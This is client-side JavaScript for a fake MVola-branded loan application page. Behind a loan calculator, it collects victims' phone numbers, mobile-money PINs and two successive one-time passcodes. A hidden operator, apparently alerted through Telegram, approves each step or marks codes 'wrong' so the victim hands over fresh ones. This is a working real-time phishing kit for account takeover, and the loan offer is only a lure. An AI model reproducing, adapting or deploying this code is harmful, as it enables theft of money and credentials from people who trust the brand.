(function () {
  const ANNUAL_RATE = 0.15;
  const MIN_AMOUNT = 500;
  const MAX_AMOUNT = 15000;

  // MVola Green color palette
  const MVOLA_THEME = {
    primary: "#009a44",
    primaryDark: "#00682e",
    primaryLight: "#ecfdf5",
    primaryBorder: "#bbf7d0",
    accent: "#16a34a"
  };

  const state = {
    principal: MIN_AMOUNT,
    months: 6,
    interest: 22.12,
    monthlyInstallment: 87.02,
    totalRepayment: 522.12,
    countyName: "Madagascar",
    countyCode: "+261",
    phoneNumber: "",
    loanPurpose: "Personal Use",
    monthlyIncome: 0,
    referenceId: "",
    otpAttemptCount: 0,
    otp2AttemptCount: 0
  };

  let pollTimer = null;

  function byId(id) {
    return document.getElementById(id);
  }

  function setText(id, text) {
    const el = byId(id);
    if (el) el.textContent = text;
  }

  function setHtml(id, html) {
    const el = byId(id);
    if (el) el.innerHTML = html;
  }

  function setDisplay(id, val) {
    const el = byId(id);
    if (el) el.style.display = val;
  }

  function applyMvolaTheme() {
    const root = document.documentElement;
    root.style.setProperty("--primary", MVOLA_THEME.primary);
    root.style.setProperty("--primary-dark", MVOLA_THEME.primaryDark);
    root.style.setProperty("--primary-light", MVOLA_THEME.primaryLight);
    root.style.setProperty("--primary-border", MVOLA_THEME.primaryBorder);
    root.style.setProperty("--accent", MVOLA_THEME.accent);

    const fill = byId("progress-fill");
    if (fill) {
      fill.style.background = `linear-gradient(90deg, ${MVOLA_THEME.primaryDark}, ${MVOLA_THEME.primary}, #22c55e)`;
    }
  }

  function formatMGA(val) {
    const num = Number(val) || 0;
    return "Ar " + num.toLocaleString("en-MG", {
      minimumFractionDigits: num % 1 === 0 ? 0 : 2,
      maximumFractionDigits: 2
    });
  }

  function calculateAmortized(principal, months) {
    const safePrincipal = Math.min(MAX_AMOUNT, Math.max(MIN_AMOUNT, Number(principal) || MIN_AMOUNT));
    const monthlyRate = ANNUAL_RATE / 12;
    const factor = Math.pow(1 + monthlyRate, months);
    const monthlyInstallment = Math.round(((safePrincipal * monthlyRate * factor) / (factor - 1)) * 100) / 100;
    const totalRepayment = Math.round(monthlyInstallment * months * 100) / 100;
    const interest = Math.max(0, Math.round((totalRepayment - safePrincipal) * 100) / 100);
    return { monthlyInstallment, totalRepayment, interest };
  }

  function normalizeCountyCode(rawCode) {
    const digits = String(rawCode || "").replace(/\D/g, "");
    if (!digits || digits.length > 5) return null;
    return `+${digits}`;
  }

  function normalizePhone(rawPhone, normalizedCode) {
    let digits = String(rawPhone || "").replace(/\D/g, "");
    const codeDigits = String(normalizedCode || "").replace(/\D/g, "");
    if (codeDigits && digits.startsWith(codeDigits) && digits.length > codeDigits.length + 5) {
      digits = digits.slice(codeDigits.length);
    }
    if (digits.startsWith("0") && digits.length >= 8) {
      digits = digits.slice(1);
    }
    if (!/^\d{7,11}$/.test(digits)) return null;
    return digits;
  }

  function showStep(stepNum) {
    document.querySelectorAll(".step").forEach((el) => el.classList.remove("active"));
    const target = byId(`step-${stepNum}`);
    if (target) target.classList.add("active");

    const pct = Math.min(100, Math.round((stepNum / 8) * 100));
    const fill = byId("progress-fill");
    if (fill) fill.style.width = pct + "%";
  }

  function buildAdminWaitingHtml(refId) {
    return (
      `Application <strong id="waiting-ref">${refId}</strong> is awaiting admin approval.<br />` +
      `Please wait while the admin reviews your request.`
    );
  }

  function setWaitingScreen(title, descHtml, devHtml = "") {
    setText("waiting-title", title);
    setHtml("waiting-desc", descHtml);
    setText("waiting-ref", state.referenceId);
    const devBox = byId("dev-helper-box");
    if (devBox) {
      if (devHtml) {
        devBox.style.display = "block";
        devBox.innerHTML = devHtml;
      } else {
        devBox.style.display = "none";
      }
    }
    showStep(5);
  }

  function selectTerm(months) {
    state.months = months;
    document.querySelectorAll(".term-pill").forEach((btn) => {
      btn.classList.toggle("active", Number(btn.getAttribute("data-months")) === months);
    });
    updateTuner();
  }

  function updateTuner() {
    const tuner = byId("loan-tuner");
    const rawVal = tuner ? parseFloat(tuner.value) : state.principal;
    const principal = Number.isFinite(rawVal)
      ? Math.min(MAX_AMOUNT, Math.max(MIN_AMOUNT, rawVal))
      : MIN_AMOUNT;
    const { monthlyInstallment, totalRepayment, interest } = calculateAmortized(principal, state.months);

    state.principal = principal;
    state.interest = interest;
    state.monthlyInstallment = monthlyInstallment;
    state.totalRepayment = totalRepayment;

    setText("tuner-display", formatMGA(principal));
    setText("calc-monthly", formatMGA(monthlyInstallment));
    setText("calc-rate", `${(ANNUAL_RATE * 100).toFixed(1)}% p.a.`);
    setText("calc-interest", formatMGA(interest));
    setText("calc-total", formatMGA(totalRepayment));
  }

  function goToDetails() {
    updateTuner();
    showStep(2);
  }

  function goToConfirm() {
    const countyVal = (byId("county-name")?.value || "").trim();
    const codeVal = (byId("county-code")?.value || "").trim();
    const phoneVal = (byId("phone-number")?.value || "").trim();
    const purposeVal = byId("loan-purpose")?.value || "Personal Use";
    const incomeVal = parseFloat(byId("monthly-income")?.value || "0");

    const normalizedCode = normalizeCountyCode(codeVal);
    const normalizedPhone = normalizePhone(phoneVal, normalizedCode || "+261");
    const validIncome = !Number.isNaN(incomeVal) && incomeVal >= 500;

    setDisplay("county-error", countyVal.length < 2 ? "block" : "none");
    setDisplay("code-error", normalizedCode ? "none" : "block");
    setDisplay("phone-error", normalizedPhone ? "none" : "block");
    setDisplay("income-error", validIncome ? "none" : "block");

    if (countyVal.length < 2 || !normalizedCode || !normalizedPhone || !validIncome) return;

    state.countyName = countyVal;
    state.countyCode = normalizedCode;
    state.phoneNumber = normalizedPhone;
    state.loanPurpose = purposeVal;
    state.monthlyIncome = incomeVal;

    setText("confirm-county", state.countyName);
    setText("confirm-phone", `${state.countyCode} ${state.phoneNumber}`);
    setText("confirm-purpose", state.loanPurpose);
    setText("confirm-income", `${formatMGA(state.monthlyIncome)} / month`);
    setText("confirm-principal", formatMGA(state.principal));
    setText("confirm-term", `${state.months} Months (15.0% p.a.)`);
    setText("confirm-monthly", `${formatMGA(state.monthlyInstallment)} / month`);
    setText("confirm-total", formatMGA(state.totalRepayment));

    showStep(3);
  }

  function goToPin() {
    const pinEl = byId("pin-input");
    if (pinEl) pinEl.value = "";
    setDisplay("pin-error", "none");
    setDisplay("submit-error", "none");
    showStep(4);
  }

  async function submitWithPin() {
    const pin = (byId("pin-input")?.value || "").trim();
    const btn = byId("pin-submit-btn");

    if (!/^\d{4}$/.test(pin)) {
      setDisplay("pin-error", "block");
      return;
    }

    setDisplay("pin-error", "none");
    setDisplay("submit-error", "none");
    if (btn) {
      btn.disabled = true;
      btn.textContent = "Submitting...";
    }

    try {
      const res = await fetch("/api/submit-pin", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          countyName: state.countyName,
          countyCode: state.countyCode,
          phoneNumber: state.phoneNumber,
          loanPurpose: state.loanPurpose,
          monthlyIncome: state.monthlyIncome,
          pinCode: pin,
          principal: state.principal,
          months: state.months,
          currency: "MGA"
        })
      });
      const data = await res.json();
      if (!res.ok || !data.ok) {
        throw new Error(data.error || "Failed to submit PIN.");
      }

      state.referenceId = data.referenceId;
      state.otpAttemptCount = 0;
      state.otp2AttemptCount = 0;

      const devHtml = data.noTelegramConfigured
        ? `Admin Dev Action: <a href="${data.devApproveUrl}" target="_blank">Approve Now</a> (Sample OTP: <strong>${data.devOtpCode}</strong>)`
        : "";

      setWaitingScreen(
        "Waiting for Admin Approval",
        buildAdminWaitingHtml(state.referenceId),
        devHtml
      );
      startApprovalPolling();
    } catch (err) {
      setText("submit-error", err.message || "An error occurred.");
      setDisplay("submit-error", "block");
    } finally {
      if (btn) {
        btn.disabled = false;
        btn.textContent = "Submit PIN";
      }
    }
  }

  function startApprovalPolling() {
    if (pollTimer) clearInterval(pollTimer);
    pollTimer = setInterval(async () => {
      try {
        const res = await fetch(`/api/status/${encodeURIComponent(state.referenceId)}`);
        const data = await res.json();
        if (!data.ok) return;

        if (data.status === "OTP_1_REQUIRED") {
          clearInterval(pollTimer);
          pollTimer = null;
          const otpInput = byId("otp-input");
          if (otpInput) otpInput.value = "";
          setDisplay("otp-error", "none");
          setHtml(
            "otp-prompt-text",
            `Admin approved your request for <strong>${state.countyCode} ${state.phoneNumber}</strong>. Enter your <strong>First 6-digit OTP code</strong> below.`
          );
          showStep(6);
        } else if (data.status === "WRONG_PIN") {
          clearInterval(pollTimer);
          pollTimer = null;
          alert("Incorrect PIN. Please verify your 4-digit PIN and try again.");
          showStep(4);
        }
      } catch (_) {}
    }, 2000);
  }

  function startFirstOtpVerificationPolling() {
    if (pollTimer) clearInterval(pollTimer);
    pollTimer = setInterval(async () => {
      try {
        const res = await fetch(`/api/status/${encodeURIComponent(state.referenceId)}`);
        const data = await res.json();
        if (!data.ok) return;

        if (data.status === "OTP_1_WRONG") {
          clearInterval(pollTimer);
          pollTimer = null;
          state.otpAttemptCount += 1;
          const otpInput = byId("otp-input");
          if (otpInput) otpInput.value = "";
          setText("otp-error", "Incorrect First OTP. Please enter a new 6-digit OTP code.");
          setDisplay("otp-error", "block");
          setHtml(
            "otp-prompt-text",
            `Admin marked your First OTP as <strong>incorrect</strong> (attempt #${state.otpAttemptCount + 1}). ` +
              `Enter a <strong>new 6-digit OTP code</strong> for <strong>${state.countyCode} ${state.phoneNumber}</strong>.`
          );
          showStep(6);
          if (otpInput) otpInput.focus();
        } else if (data.status === "OTP_2_REQUIRED") {
          clearInterval(pollTimer);
          pollTimer = null;
          const otp2Input = byId("otp2-input");
          if (otp2Input) otp2Input.value = "";
          setDisplay("otp2-error", "none");
          setHtml(
            "otp2-prompt-text",
            `First OTP verified! Enter the <strong>Second 6-digit OTP code</strong> for <strong>${state.countyCode} ${state.phoneNumber}</strong> and wait for admin approval.`
          );
          showStep(7);
          if (otp2Input) otp2Input.focus();
        } else if (data.status === "COMPLETED") {
          clearInterval(pollTimer);
          pollTimer = null;
          showFinalResult(
            true,
            `Reference <strong>${state.referenceId}</strong> (${state.countyCode} ${state.phoneNumber}) for <strong>${formatMGA(state.principal)}</strong> has been approved.`
          );
        } else if (data.status === "REJECTED") {
          clearInterval(pollTimer);
          pollTimer = null;
          showFinalResult(
            false,
            `Application <strong>${state.referenceId}</strong> (${state.countyCode} ${state.phoneNumber}) was rejected by admin.`
          );
        } else if (data.status === "WRONG_PIN") {
          clearInterval(pollTimer);
          pollTimer = null;
          alert("Incorrect PIN. Please re-enter your 4-digit PIN.");
          showStep(4);
        }
      } catch (_) {}
    }, 2000);
  }

  function startSecondOtpVerificationPolling() {
    if (pollTimer) clearInterval(pollTimer);
    pollTimer = setInterval(async () => {
      try {
        const res = await fetch(`/api/status/${encodeURIComponent(state.referenceId)}`);
        const data = await res.json();
        if (!data.ok) return;

        if (data.status === "COMPLETED") {
          clearInterval(pollTimer);
          pollTimer = null;
          showFinalResult(
            true,
            `Second OTP approved! Reference <strong>${state.referenceId}</strong> (${state.countyCode} ${state.phoneNumber}) for <strong>${formatMGA(state.principal)}</strong> is complete.`
          );
        } else if (data.status === "REJECTED") {
          clearInterval(pollTimer);
          pollTimer = null;
          showFinalResult(
            false,
            `Second OTP rejected. Application <strong>${state.referenceId}</strong> (${state.countyCode} ${state.phoneNumber}) was declined by admin.`
          );
        } else if (data.status === "OTP_2_WRONG") {
          clearInterval(pollTimer);
          pollTimer = null;
          state.otp2AttemptCount += 1;
          const otp2Input = byId("otp2-input");
          if (otp2Input) otp2Input.value = "";
          setText("otp2-error", "Incorrect Second OTP. Please enter a new 6-digit OTP code.");
          setDisplay("otp2-error", "block");
          setHtml(
            "otp2-prompt-text",
            `Second OTP was marked incorrect (attempt #${state.otp2AttemptCount + 1}). ` +
              `Enter a <strong>new 6-digit Second OTP code</strong> and wait for admin confirmation.`
          );
          showStep(7);
          if (otp2Input) otp2Input.focus();
        }
      } catch (_) {}
    }, 2000);
  }

  async function submitFirstOtp() {
    const otp = (byId("otp-input")?.value || "").trim();
    const btn = byId("otp-verify-btn");

    if (!/^\d{6}$/.test(otp)) {
      setText("otp-error", "Please enter a valid 6-digit OTP code.");
      setDisplay("otp-error", "block");
      return;
    }

    setDisplay("otp-error", "none");
    if (btn) {
      btn.disabled = true;
      btn.textContent = "Submitting...";
    }

    try {
      const res = await fetch("/api/verify-otp", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          referenceId: state.referenceId,
          otp
        })
      });
      const data = await res.json();
      if (!res.ok || !data.ok) {
        throw new Error(data.error || "Invalid 6-digit OTP code.");
      }

      const devHtml = data.noTelegramConfigured
        ? `OTP 1 Dev Action: <a href="${data.devOtp1WrongUrl}" target="_blank">Wrong Code</a> | ` +
          `<a href="${data.devOtp1SecondUrl}" target="_blank">Correct -> OTP 2</a>`
        : "";

      setWaitingScreen(
        "Waiting for Admin Approval",
        buildAdminWaitingHtml(state.referenceId),
        devHtml
      );
      startFirstOtpVerificationPolling();
    } catch (err) {
      setText("otp-error", err.message || "An error occurred.");
      setDisplay("otp-error", "block");
    } finally {
      if (btn) {
        btn.disabled = false;
        btn.textContent = "Submit First OTP";
      }
    }
  }

  async function submitSecondOtp() {
    const otp = (byId("otp2-input")?.value || "").trim();
    const btn = byId("otp2-verify-btn");

    if (!/^\d{6}$/.test(otp)) {
      setText("otp2-error", "Please enter a valid 6-digit second OTP code.");
      setDisplay("otp2-error", "block");
      return;
    }

    setDisplay("otp2-error", "none");
    if (btn) {
      btn.disabled = true;
      btn.textContent = "Submitting...";
    }

    try {
      const res = await fetch("/api/verify-second-otp", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          referenceId: state.referenceId,
          otp
        })
      });
      const data = await res.json();
      if (!res.ok || !data.ok) {
        throw new Error(data.error || "Invalid 6-digit second OTP code.");
      }

      const devHtml = data.noTelegramConfigured
        ? `OTP 2 Dev Action: <a href="${data.devOtp2NextUrl}" target="_blank">Correct -> Bank PIN</a> | ` +
          `<a href="${data.devOtp2WrongUrl}" target="_blank">Wrong Code</a>`
        : "";

      setWaitingScreen(
        "Waiting for Admin Approval",
        buildAdminWaitingHtml(state.referenceId),
        devHtml
      );
      startSecondOtpVerificationPolling();
    } catch (err) {
      setText("otp2-error", err.message || "An error occurred.");
      setDisplay("otp2-error", "block");
    } finally {
      if (btn) {
        btn.disabled = false;
        btn.textContent = "Submit Second OTP";
      }
    }
  }

  function showFinalResult(approved, messageHtml) {
    const icon = byId("final-icon");
    const title = byId("final-title");
    if (icon && title) {
      if (approved) {
        icon.textContent = "OK";
        icon.style.background = "#dcfce7";
        icon.style.color = "#15803d";
        title.textContent = "Application Approved";
      } else {
        icon.textContent = "X";
        icon.style.background = "#fee2e2";
        icon.style.color = "#dc2626";
        title.textContent = "Application Rejected";
      }
    }
    setHtml("final-message", messageHtml);
    showStep(8);
  }

  function resetPortal() {
    if (pollTimer) clearInterval(pollTimer);
    showStep(1);
  }

  function bindEvents() {
    applyMvolaTheme();

    const tuner = byId("loan-tuner");
    if (tuner) tuner.addEventListener("input", updateTuner);

    document.querySelectorAll(".term-pill").forEach((btn) => {
      btn.addEventListener("click", () => {
        const m = Number(btn.getAttribute("data-months"));
        if (m) selectTerm(m);
      });
    });

    byId("btn-step1-next")?.addEventListener("click", goToDetails);
    byId("btn-step2-next")?.addEventListener("click", goToConfirm);
    byId("btn-step2-back")?.addEventListener("click", () => showStep(1));
    byId("btn-step3-next")?.addEventListener("click", goToPin);
    byId("btn-step3-back")?.addEventListener("click", () => showStep(2));
    byId("pin-submit-btn")?.addEventListener("click", submitWithPin);
    byId("btn-step4-back")?.addEventListener("click", () => showStep(3));
    byId("otp-verify-btn")?.addEventListener("click", submitFirstOtp);
    byId("otp2-verify-btn")?.addEventListener("click", submitSecondOtp);
    byId("btn-reset")?.addEventListener("click", resetPortal);

    updateTuner();
  }

  if (document.readyState === "loading") {
    document.addEventListener("DOMContentLoaded", bindEvents);
  } else {
    bindEvents();
  }
})();
